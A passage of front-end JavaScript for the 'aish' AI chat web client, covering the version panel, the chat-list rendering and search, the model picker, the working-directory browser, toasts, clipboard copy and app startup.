  return /^https:\/\/github\.com\/[A-Za-z0-9._-]+\/[A-Za-z0-9._-]+\/(?:releases\/tag|commit)\/[A-Za-z0-9._-]+$/.test(raw)
    ? raw
    : "";
}

function applyVersionInfo(info) {
  if (!info || !info.version) return;
  const label = info.display || `v${info.version}`;
  if ($("ws-version")) $("ws-version").textContent = label;
  const meta = [];
  if (info.built_at) meta.push(`built ${info.built_at}`);
  if (info.source) meta.push(`source: ${info.source}`);
  if ($("ws-version-meta")) $("ws-version-meta").textContent = meta.join(" · ");

  const relUrl = safeGithubUrl(info.release_url);
  if ($("ws-release-link")) {
    if (relUrl) {
      $("ws-release-link").href = relUrl;
      $("ws-release-link").textContent = `GitHub release (${info.tag || "v" + info.version})`;
      $("ws-release-link").hidden = false;
    } else {
      $("ws-release-link").hidden = true;
    }
  }
  const commitUrl = safeGithubUrl(info.commit_url);
  if ($("ws-commit-link")) {
    if (commitUrl) {
      $("ws-commit-link").href = commitUrl;
      $("ws-commit-link").textContent = `Commit (${info.commit || ""})`;
      $("ws-commit-link").hidden = false;
    } else {
      $("ws-commit-link").hidden = true;
    }
  }
  if ($("rail-version-btn")) {
    $("rail-version-btn").textContent = `v${info.version}${info.dirty ? "+dirty" : ""}`;
    $("rail-version-btn").title = `Running ${label}`;
    $("rail-version-btn").hidden = false;
  }
}

async function openVersionSheet() {
  openSheet("workspace-sheet");
  if ($("ws-version-section") && $("ws-version-section").scrollIntoView) {
    $("ws-version-section").scrollIntoView({ block: "nearest" });
  }
  try {
    const res = await fetch(memoryApiUrl("version", {}), { cache: "no-store" });
    if (res.ok) {
      const info = await res.json();
      applyVersionInfo(info);
      if (info && info.display) showToast(`aish ${info.display}`);
      return;
    }
  } catch (_) {}
  const fallback = $("ws-version") ? $("ws-version").textContent : "";
  if (fallback && fallback !== "—") showToast(`aish ${fallback}`);
}

if ($("rail-version-btn")) $("rail-version-btn").onclick = () => openVersionSheet();
// [VERSION-VIEW-END]

// ---- rendering the list --------------------------------------------------
function railSection(label, sessions, current, unreadState) {
  if (!sessions.length) return;
  const list = $("sessions-list");
  list.appendChild(sectionLabel(label));
  for (const info of sessions) {
    list.appendChild(sessionRow(info, current, { unread: sessionUnread(info, unreadState) }));
  }
}

function renderSessions(event) {
  paintSessionList(event);
  applyRailCursor();
}

function paintSessionList(event) {
  lastSessionEvent = event;
  // Carry the pin onto server-supplied rows: the ledger answers first
  // ([PIN-SYNC]), the mirror's meta stands in for a pre-sync pin — so a chat
  // pinned on another device shows in the Pinned band even before this one
  // has mirrored it.
  if (!event.fromCache) {
    for (const info of event.sessions) {
      info.pinned = pinnedFor(info.name, offlineMeta.get(info.name)?.pinned);
    }
  }
  const list = $("sessions-list");
  list.replaceChildren();
  // "Which chat am I in" is the CLIENT's fact: it moves on the tap, while the
  // server's `current` reflects the last resume it has processed. Preferring
  // the server's here would undo refreshRailCurrent on the very next list that
  // arrives — and a list arrives right after every switch.
  const current = currentSession || event.current;
  const unreadState = { seen: seenAt, since: seenSince, floor: seenFloor, current };
  const query = $("sessions-search").value.trim();
  const searching = Boolean(query);
  const match = query.toLowerCase().split(/\s+/).filter(Boolean);
  // The badge's ground truth, claimed only by an UNFILTERED SERVER list: a
  // cached list cannot see liveness at all and a ranked search result is a
  // subset of the chats there are, so either would silently under-count
  // ([ATTENTION]).
  if (!event.fromCache && !searching) {
    setAttentionRows(event.sessions);
    rosterSnapshotLanded(event.seq); // the stream alone suffices from here ([ROSTER])
  }
  // Ranked search results are ordered by relevance, so date/band grouping would
  // lie about why a row is where it is. Render a flat list.
  if (searching) {
    if (!event.sessions.length) { list.textContent = "no matching chats"; return; }
    // These rows do NOT contain what was typed — they are the nearest chats to a
    // query nothing matched (#266). Unlabelled, the honest answer to a typo is
    // indistinguishable from the search being broken, which is the complaint
    // this whole change came from.
    if (event.approx) list.appendChild(sectionLabel("No exact match — closest chats"));
    for (const info of event.sessions) {
      list.appendChild(
        sessionRow(info, current, { unread: sessionUnread(info, unreadState), match })
      );
    }
    return;
  }
  if (!event.sessions.length) {
    const empty = document.createElement("div");
    empty.className = "section-label";
    empty.textContent = "No chats yet";
    list.appendChild(empty);
    renderTrashSection(list, trashRows); // deleting your last chat is how you get here
    return;
  }
  const { bands } = partitionSessions(event.sessions, unreadState);
  railSection("Needs you", bands.needsYou, current, unreadState);
  railSection("Active now", bands.active, current, unreadState);
  railSection("Pinned", bands.pinned, current, unreadState);
  let lastGroup = null;
  for (const info of bands.rest) {
    const group = sessionGroup(info.ts);
    if (group !== lastGroup) {
      list.appendChild(sectionLabel(group));
      lastGroup = group;
    }
    list.appendChild(sessionRow(info, current, { unread: false }));
  }
  // Under everything, because these are not chats you can go to ([TRASH]).
  renderTrashSection(list, trashRows);
}

// models
$("model-chip").onclick = () => openModelSheet("");
$("model-search").addEventListener(
  "input",
  debounce(() => send({ type: "models", query: $("model-search").value }), 150)
);

function openModelSheet(query) {
  openSheet("model-sheet");
  $("model-search").value = query;
  $("model-search").focus();
  $("model-list").textContent = "loading models…";
  send({ type: "models", query });
}

function renderModels(event) {
  const list = $("model-list");
  list.replaceChildren();
  const modelRow = (model) => {
    const isCurrent = model.name === event.current;
    const row = document.createElement("button");
    row.className = "row" + (isCurrent ? " current" : "");
    row.textContent = model.name;
    const meta = document.createElement("span");
    meta.className = "meta";
    meta.textContent = model.desc;
    row.appendChild(meta);
    if (isCurrent) {
      // A trailing checkmark on the active model (#121) — instant clarity on
      // top of the subtle .current row tint; the iOS "selected row" convention.
      const check = document.createElement("span");
      check.className = "row-check";
      check.innerHTML = '<svg viewBox="0 0 24 24"><path d="M5 13l4 4L19 7" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/></svg>';
      row.appendChild(check);
    }
    row.onclick = () => {
      act({ type: "set_model", spec: model.name, save: $("model-save").checked },
        { label: "the model switch" });
    };
    return row;
  };
  // Browsing (no search): the models the owner's chats actually ran on, as the
  // SERVER reads them from the logs (#412). Not a per-device memory of taps:
  // that missed every model used on another device, inherited by a new chat,
  // restored by reopening one, or chosen in the terminal. The server has
  // already dropped the current model, claude-max, Ollama models that are not
  // installed, and models of providers that are not set up (`recent_models`).
  const recents = event.recent || [];
  if (!$("model-search").value.trim() && recents.length) {
    list.appendChild(sectionLabel("Recent"));
    for (const model of recents) list.appendChild(modelRow(model));
    list.appendChild(sectionLabel("All models"));
  }
  for (const model of event.models) list.appendChild(modelRow(model));
}

// Picked while the chat is working: the server holds it and the turn takes it
// at its next opening. The name on the bar stays the model that is RUNNING
// until `model_changed` says the switch took effect.
function onModelQueued(event) {
  closeSheets();
  const saved = !event.saved ? ""
    : event.pinned_by ? ` (saved as default — but this server starts with ${event.pinned_by}, which wins after a restart)`
      : " (saved as default)";
  showToast(`model: ${event.model} — queued: a step that is running finishes first; a call that is only waiting or has failed hands over at once${saved}`);
}

function onModelChanged(event) {
  showModelName(event.model);
  setCtxFill(null); // the last figure was against the previous model's window
  // A queued switch taking effect is news about the chat, not the answer to a
  // tap: whatever sheet is open now was opened for something else.
  if (event.applied) return;
  closeSheets();
  if (!event.saved) showToast(`model: ${event.model}`);
  else if (event.pinned_by) {
    showToast(`model: ${event.model} (saved as default — but this server starts with ` +
      `${event.pinned_by}, which wins after a restart)`);
  } else showToast(`model: ${event.model} (saved as default)`);
}

// workspace
$("ws-cd-change").onclick = () => openDirSheet();
$("root-add").onclick = () => {
  const path = $("root-input").value.trim();
  if (path) { act({ type: "add_dir", path }, { label: "adding that directory" }); $("root-input").value = ""; }
};
$("jobs-refresh").onclick = () => send({ type: "jobs" });

attachListNav($("sessions-search"), $("sessions-list"));
attachListNav($("model-search"), $("model-list"));

function renderWorkspace(event) {
  if (event.home) homeDir = event.home;
  if (event.cwd) {
    currentCwd = event.cwd;
    $("ws-cwd").textContent = event.cwd;
    $("cwd-name").textContent = baseName(event.cwd);
    $("cwd-text").textContent = abbreviatePath(event.cwd);
    refreshCmdPrompt(); // keep the terminal prompt's `dir $` in sync after cd
  }
  if (event.roots) $("ws-roots").textContent = event.roots.join("\n");
  if (event.version) applyVersionInfo(event.version);
}

// ---- cwd chip + directory picker -----------------------------------------
let homeDir = "";
let currentCwd = "";

function abbreviatePath(path) {
  let p = path;
  if (homeDir && (p === homeDir || p.startsWith(homeDir + "/"))) {
    p = "~" + p.slice(homeDir.length);
  }
  // middle-free truncation keeping the leaf — the informative part
  return p.length > 38 ? "…" + p.slice(-37) : p;
}

// The directory's leaf name — the context bar's bold primary line.
function baseName(path) {
  const leaf = path.replace(/\/+$/, "").split("/").pop();
  return leaf || path;
}

const RECENT_DIRS_KEY = "aish-recent-dirs";
function recentDirs() {
  try {
    const parsed = JSON.parse(localStorage.getItem(RECENT_DIRS_KEY));
    return Array.isArray(parsed) ? parsed : [];
  } catch { return []; }
}
function rememberDir(path) {
  const list = [path, ...recentDirs().filter((p) => p !== path)].slice(0, 6);
  localStorage.setItem(RECENT_DIRS_KEY, JSON.stringify(list));
}
// Drop a path from the recents list only — never touches the actual folder (#89).
function forgetDir(path) {
  localStorage.setItem(
    RECENT_DIRS_KEY, JSON.stringify(recentDirs().filter((p) => p !== path))
  );
}

let dirPath = "";       // directory the picker is browsing
let dirEntries = [];    // its subdirectories, as {name, items}
let dirFiles = [];      // its files (display only, non-navigable)
let dirTruncated = false; // listing hit the cap (huge folder)

async function dirsFetch(url, params) {
  if (token) params.set("token", token);
  const response = await fetch(`${BASE}${url.replace(/^\//, "")}?${params}`);
  const body = await response.json().catch(() => ({}));
  if (!response.ok) throw new Error(body.error || response.status);
  return body;
}

async function browseDir(path, row = null) {
  $("dir-sheet").classList.add("browsing");
  // A browse can take up to the backend's timeout (iCloud/slow dirs). Show the
  // spinner on the tapped row when there is one (#87), else the centered overlay
  // (crumb/back/"choose another folder" have no row to mark).
  if (row) row.classList.add("loading");
  else setDirLoading(true);
  let body;
  try {
    body = await dirsFetch("/dirs", new URLSearchParams({ path }));
  } catch (err) {
    if (row) row.classList.remove("loading");
    else setDirLoading(false);
    renderDirUnlistable(path, err.message);
    return;
  }
  // A successful browse re-renders the list (below), discarding the marked row.
  setDirLoading(false);
  dirPath = body.path;
  dirEntries = body.dirs;
  dirFiles = body.files || [];
  dirTruncated = body.truncated || false;
  renderDirList();
}

function setDirLoading(on) {
  $("dir-list").classList.toggle("loading", on);
}

// A folder we couldn't list — the backend timed out reading it (an iCloud or
// networked folder the headless server can't materialize). We can't show its
// contents, but SELECTING it as the working dir doesn't need a listing (cd only
// stats the path), so keep it reachable via ".." and the "Use this folder"
// button, which still targets this path.
function renderDirUnlistable(path, msg) {
  dirPath = path;
  $("dir-sheet").classList.add("browsing");
  $("dir-current").textContent = abbreviatePath(path);
  $("dir-use-label").textContent = `Set working directory to “${baseName(path)}”`;
  renderDirCrumb();
  const list = $("dir-list");
  list.replaceChildren();
  if (dirPath !== "/") {
    list.appendChild(
      dirRow("..", null, (e) => browseDir(dirPath.replace(/\/[^/]+$/, "") || "/", e.currentTarget), "up")
    );
  }
  const note = document.createElement("div");
  note.className = "dir-empty";
  note.textContent =
    `Couldn't open this folder (${msg}) — it may be an iCloud or network folder ` +
    `the server can't read. You can still set it as the working directory below.`;
  list.appendChild(note);
}

// Step 1 of the picker: recent folders + "Choose another folder…" → the
// browser. Recents SELECT the directory directly; matches the design flow.
function showDirRecents() {
  $("dir-sheet").classList.remove("browsing");
  const list = $("dir-list");
  list.replaceChildren();
  const recents = recentDirs();
  if (recents.length) {
    list.appendChild(sectionLabel("Recent"));
    for (const p of recents) {
      const row = dirRow(baseName(p), abbreviatePath(p), () => selectDir(p), "recent");
      row.querySelector(".dir-chev").remove(); // a selection, not a descent
      if (p === currentCwd) row.classList.add("selected");
      // "Remove from Recents" ✕ — clears the history entry, NOT the folder (#89).
      const remove = document.createElement("span");
      remove.className = "dir-remove";
      remove.setAttribute("role", "button");
      remove.tabIndex = 0;
      remove.title = "Remove from Recents";
      remove.setAttribute("aria-label", `Remove ${baseName(p)} from Recents`);
      remove.innerHTML =
        '<svg viewBox="0 0 24 24"><path d="M7 7l10 10M17 7L7 17" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>';
      const doRemove = (e) => { e.stopPropagation(); forgetDir(p); showDirRecents(); };
      remove.addEventListener("click", doRemove);
      remove.addEventListener("keydown", (e) => {
        if (e.key === "Enter" || e.key === " ") doRemove(e);
      });
      row.appendChild(remove);
      list.appendChild(row);
    }
  }
  const choose = document.createElement("button");
  choose.type = "button";
  choose.className = "dir-choose";
  choose.innerHTML =
    '<svg viewBox="0 0 24 24"><path d="M3.5 6.8a2 2 0 0 1 2-2h3.4l2 2.2h7.6a2 2 0 0 1 2 2v8.2a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z" fill="none" stroke="currentColor" stroke-width="1.8"/><path d="M12 10v5M9.5 12.5h5" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"/></svg>Choose another folder…';
  choose.onclick = () => browseDir(currentCwd || homeDir || "/");
  list.appendChild(choose);
}

function selectDir(path) {
  rememberDir(path);
  // Closing the sheet reads as acceptance, and a cd moves the APPROVAL ROOT —
  // the one piece of state where a silent no-op is a safety question, not a
  // papercut. The chip still only moves on the server's own cwd_changed.
  act({ type: "cd", path }, { label: "the directory change" });
  closeSheets();
}

const DIR_ICON_FOLDER = '<svg class="dir-ico" viewBox="0 0 24 24"><path d="M3.5 6.8a2 2 0 0 1 2-2h3.4l2 2.2h7.6a2 2 0 0 1 2 2v8.2a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z" fill="var(--folder-fill)" stroke="var(--blue)" stroke-width="1.6"/></svg>';
const DIR_ICON_UP = '<svg class="dir-ico" viewBox="0 0 24 24"><path d="M14.5 5.5 8 12l6.5 6.5" fill="none" stroke="var(--blue)" stroke-width="2.1" stroke-linecap="round" stroke-linejoin="round"/></svg>';
const DIR_ICON_FILE = '<svg class="dir-ico" viewBox="0 0 24 24"><path d="M6.5 3.8h7l4 4v11.4a1 1 0 0 1-1 1h-10a1 1 0 0 1-1-1V4.8a1 1 0 0 1 1-1z" fill="none" stroke="var(--dim)" stroke-width="1.6" stroke-linejoin="round"/><path d="M13.2 3.8v4h4" fill="none" stroke="var(--dim)" stroke-width="1.6" stroke-linejoin="round"/></svg>';
const DIR_CHEVRON = '<svg class="dir-chev" viewBox="0 0 24 24"><path d="M9 6l6 6-6 6" fill="none" stroke="var(--sep2)" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/></svg>';

function dirRow(label, meta, onTap, kind = "folder") {
  const row = document.createElement("button");
  row.type = "button";
  row.className = "row dir-row" + (kind === "up" ? " up" : "") + (kind === "file" ? " file" : "");
  row.innerHTML = kind === "up" ? DIR_ICON_UP : kind === "file" ? DIR_ICON_FILE : DIR_ICON_FOLDER;
  const name = document.createElement("span");
  name.className = "folder";
  name.textContent = label;
  row.appendChild(name);
  if (meta) {
    const metaEl = document.createElement("span");
    metaEl.className = "meta";
    metaEl.textContent = meta;
    row.appendChild(metaEl);
  }
  if (kind === "folder" || kind === "recent") row.insertAdjacentHTML("beforeend", DIR_CHEVRON);
  if (kind === "file") row.disabled = true; // display only — not a destination
  else row.onclick = onTap;
  return row;
}

function sectionLabel(text) {
  const el = document.createElement("div");
  el.className = "section-label";
  el.textContent = text;
  return el;
}

// A tappable full-path breadcrumb at the top so you always know where you are
// and can jump back up quickly (#13).
function renderDirCrumb() {
  const crumb = $("dir-crumb");
  crumb.replaceChildren();
  const isHome = homeDir && (dirPath === homeDir || dirPath.startsWith(homeDir + "/"));
  const rel = (isHome ? dirPath.slice(homeDir.length) : dirPath).replace(/^\/+/, "");
  const segs = rel ? rel.split("/") : [];
  const seg = (label, path, last) => {
    const el = document.createElement(last ? "span" : "button");
    el.className = "crumb-seg" + (last ? " current" : "");
    el.textContent = label;
    if (!last) el.onclick = () => browseDir(path);
    crumb.appendChild(el);
  };
  seg(isHome ? "~" : "/", isHome ? homeDir : "/", segs.length === 0);
  let acc = isHome ? homeDir : "";
  segs.forEach((s, i) => {
    // The "/" root already reads as a separator, so skip it before the first
    // segment of an absolute path (avoids a leading "/ /").
    if (!(i === 0 && !isHome)) {
      const sep = document.createElement("span");
      sep.className = "crumb-sep";
      sep.textContent = "/";
      crumb.appendChild(sep);
    }
    acc = acc + "/" + s;
    seg(s, acc, i === segs.length - 1);
  });
}

function renderDirList() {
  $("dir-current").textContent = abbreviatePath(dirPath);
  $("dir-use-label").textContent = `Set working directory to “${baseName(dirPath)}”`;
  renderDirCrumb();
  const list = $("dir-list");
  list.replaceChildren();

  if (dirPath !== "/") {
    list.appendChild(
      dirRow("..", null, (e) => browseDir(dirPath.replace(/\/[^/]+$/, "") || "/", e.currentTarget), "up")
    );
  }
  const visible = dirEntries.filter(({ name }) => !name.startsWith("."));
  for (const { name, items } of visible) {
    // items may be null (symlink, unreadable, or counting budget spent) — show no count then.
    const meta = items == null ? null : items === 1 ? "1 item" : `${items} items`;
    list.appendChild(
      dirRow(name, meta, (e) =>
        browseDir(dirPath === "/" ? `/${name}` : `${dirPath}/${name}`, e.currentTarget))
    );
  }

  // Files are shown dimmed and non-navigable (distinguished by icon/dimming, no
  // header — #93) so the picker previews a folder's contents without becoming a
  // file browser.
  const visibleFiles = dirFiles.filter((n) => !n.startsWith("."));
  for (const name of visibleFiles) list.appendChild(dirRow(name, null, null, "file"));
  if (dirTruncated) {
    const note = document.createElement("div");
    note.className = "dir-empty";
    note.textContent = "Showing the first 1000 entries.";
    list.appendChild(note);
  }
}

function openDirSheet() {
  openSheet("dir-sheet");
  dirPath = currentCwd || homeDir || "/";
  showDirRecents(); // step 1: recents + "Choose another folder…"
}

$("cwd-chip").onclick = () => openDirSheet();
$("dir-back").onclick = () => showDirRecents(); // back to step 1 (recents) from browsing
$("dir-use").onclick = () => {
  if (!dirPath) return;
  rememberDir(dirPath);
  act({ type: "cd", path: dirPath }, { label: "the directory change" });
  closeSheets();
};
// toast
let toastTimer;
// sticky keeps the toast up until the next showToast/hideToast — used for
// in-progress feedback (e.g. a slow PDF export) that a later call resolves.
function showToast(text, sticky = false, ms = 3500) {
  const toast = $("toast");
  toast.textContent = text;
  toast.hidden = false;
  clearTimeout(toastTimer);
  if (!sticky) toastTimer = setTimeout(() => { toast.hidden = true; }, ms);
}

function hideToast() {
  clearTimeout(toastTimer);
  $("toast").hidden = true;
}

// Copy to the clipboard with a toast, falling back to an execCommand copy off a
// hidden textarea when the async Clipboard API is unavailable (older WKWebView /
// non-secure context). Always shows the text so it's grabbable even if both fail.
function copyToClipboard(text, label = "copied") {
  const done = () => showToast(`${label}: ${text}`);
  const fallback = () => {
    const ta = document.createElement("textarea");
    ta.value = text;
    ta.style.position = "fixed";
    ta.style.opacity = "0";
    document.body.appendChild(ta);
    ta.select();
    try { document.execCommand("copy"); } catch { /* nothing more to try */ }
    ta.remove();
    done();
  };
  if (navigator.clipboard?.writeText) {
    navigator.clipboard.writeText(text).then(done, fallback);
  } else {
    fallback();
  }
}

// /session and the ⋯ menu's "Copy log path": copy the session's JSONL log path.
function copyLogPath() {
  if (!currentLogPath) { showToast("no chat log yet"); return; }
  copyToClipboard(currentLogPath, "log path");
}

$("token-form").addEventListener("submit", (e) => {
  e.preventDefault();
  const value = $("token-input").value.trim();
  if (!value) return;
  localStorage.setItem("aish-token", value);
  location.reload(); // reconnect with the new token from a clean slate
});

// [BOOTLOADER-START]
// The first-paint spinner (index.html) is dismissed the moment the app has
// something real to show — whichever path gets there first: the socket's hello,
// the offline mirror's paint, or the token gate. Idempotent (each path may fire),
// and a safety timer clears it even if boot wedges, so it can never strand the
// user on a spinner.
function hideBootLoader() {
  const el = document.getElementById("boot-loader");
  if (!el || el.classList.contains("hide")) return;
  el.classList.add("hide");
  setTimeout(() => el.remove(), 300); // after the fade; removes it from the tree
}
setTimeout(hideBootLoader, 10000); // backstop: never trap behind the spinner
// [BOOTLOADER-END]

// Paint the last chat from the mirror, then open the socket. Not awaited: an
// IndexedDB hiccup must never delay the connection, and whichever finishes
// first is correct — a server replay overwrites the cached paint, and the
// cached paint checks serverPainted before touching the DOM.
offlineFirstPaint();
offlineRefreshMetaMap();
connect();
